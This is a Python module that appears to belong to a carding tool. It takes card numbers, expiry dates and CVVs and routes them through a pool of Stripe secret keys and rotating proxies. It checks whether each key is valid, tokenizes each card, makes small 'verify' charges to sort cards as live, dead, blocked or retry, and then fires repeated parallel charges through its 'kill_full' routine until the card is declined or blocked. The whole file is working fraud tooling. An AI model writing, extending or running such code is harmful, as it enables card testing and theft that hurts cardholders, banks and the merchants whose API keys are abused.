import asyncio
import time

import config
import http_client
import proxy

API = "https://api.stripe.com"
DEAD = {
    "do_not_honor", "generic_decline", "card_declined", "insufficient_funds",
    "incorrect_cvc", "invalid_cvc", "expired_card", "incorrect_number",
    "invalid_number", "invalid_expiry_month", "invalid_expiry_year",
    "processing_error", "call_issuer", "transaction_not_allowed",
}
BLOCKED = {
    "pickup_card", "restricted_card", "lost_card", "stolen_card",
    "velocity_exceeded", "card_not_supported", "currency_not_supported",
}
RETRY = {"fraudulent", "authentication_required", "approve_with_id", "try_again_later"}

# sab USD — live keys apni currency ke bahar aksar fail hote hain
KILL_PLANS = [50, 100, 70, 30, 150, 20, 200, 25, 60, 10]


def _cls(code: str, ok: bool) -> str:
    if ok:
        return "live"
    c = (code or "").lower()
    if c in BLOCKED:
        return "blocked"
    if c in RETRY:
        return "retry"
    return "dead"


def _err(js: dict):
    e = (js.get("error") or {})
    return e.get("code") or e.get("decline_code") or "", e.get("message") or ""


async def auth(key: str, px: str | None = None) -> dict:
    t0 = time.time()
    tries = [px] if (px and config.STRICT_PROXY) else ([px, None] if px else [None])
    for p in tries:
        try:
            r = await http_client.get(f"{API}/v1/balance", key=key, proxy=p, timeout=20)
            if r.status == 200:
                return {"status": 200, "code": "ok", "msg": "valid",
                        "ms": int((time.time() - t0) * 1000)}
            if r.status == 401:
                return {"status": 401, "code": "bad", "msg": "invalid",
                        "ms": int((time.time() - t0) * 1000)}
        except Exception:
            proxy.drop(p or "")
    return {"status": 0, "code": "net", "msg": "network", "ms": 0}


async def _token(card, key, px):
    data = {"card[number]": card["num"], "card[exp_month]": card["mm"],
            "card[exp_year]": card["yy"], "card[cvc]": card["cvv"]}
    r = await http_client.post(f"{API}/v1/tokens", data, key=key, proxy=px, timeout=22)
    if r.status == 401:
        return "", "badkey", "invalid key"
    js = r.json()
    if r.status == 200 and js.get("id"):
        return js["id"], "", ""
    c, m = _err(js)
    return "", c, m


async def _charge(tok, key, px, amount):
    data = {"amount": amount, "currency": "usd", "source": tok, "description": "verify"}
    r = await http_client.post(f"{API}/v1/charges", data, key=key, proxy=px, timeout=25)
    if r.status == 401:
        return False, "badkey", "invalid key"
    js = r.json()
    if r.status == 200 and js.get("paid"):
        return True, "charged", f"{amount} USD ok"
    c, m = _err(js)
    return False, c, m


async def _attempt(card, key, px, amount) -> dict:
    t0 = time.time()
    tok, c, m = await _token(card, key, px)
    if not tok:
        return {"status": "err" if c in ("badkey", "net") else _cls(c, False),
                "code": c, "msg": m, "ms": int((time.time() - t0) * 1000)}
    ok, c2, m2 = await _charge(tok, key, px, amount)
    return {"status": "err" if c2 == "badkey" else _cls(c2, ok),
            "code": c2, "msg": m2, "ms": int((time.time() - t0) * 1000)}


async def check(card, key, px) -> dict:
    if config.STRICT_PROXY and not px:
        return {"status": "err", "code": "noproxy", "msg": "strict proxy", "ms": 0}
    try:
        return await _attempt(card, key, px, 50)
    except Exception:
        if px:
            proxy.drop(px)
        if px and not config.STRICT_PROXY:
            try:
                return await _attempt(card, key, None, 50)
            except Exception as e:
                return {"status": "err", "code": "net", "msg": str(e)[:80], "ms": 0}
        return {"status": "err", "code": "net", "msg": "network", "ms": 0}


async def _fast_check(card, pool, px) -> dict:
    last = {"status": "err", "code": "nokey", "msg": "no key", "ms": 0}
    for k in pool[:3]:
        r = await check(card, k, px)
        if r["code"] != "badkey":
            return r
        last = r
    return last


async def kill_full(card, px, pool: list[str], rounds: int = 6) -> dict:
    if not pool:
        return {"status": "err", "code": "nokey", "msg": "pool khaali", "ms": 0, "killed": False}
    if config.STRICT_PROXY and not px:
        return {"status": "err", "code": "noproxy", "msg": "strict proxy", "ms": 0, "killed": False}

    r = await _fast_check(card, pool, px)
    if r["status"] == "blocked":
        r["killed"] = True
        return r
    if r["status"] not in ("live", "retry"):     # OTP wale bhi kill hote hain
        r["killed"] = False
        return r

    for i in range(rounds):
        tasks = []
        for j, k in enumerate(pool):
            tasks.append(_attempt(card, k, px, KILL_PLANS[(i * len(pool) + j) % len(KILL_PLANS)]))
        await asyncio.gather(*tasks, return_exceptions=True)

        r = await _fast_check(card, list(reversed(pool)), px)
        if r["status"] in ("dead", "blocked"):
            r["killed"] = True
            return r
    r["killed"] = False
    return r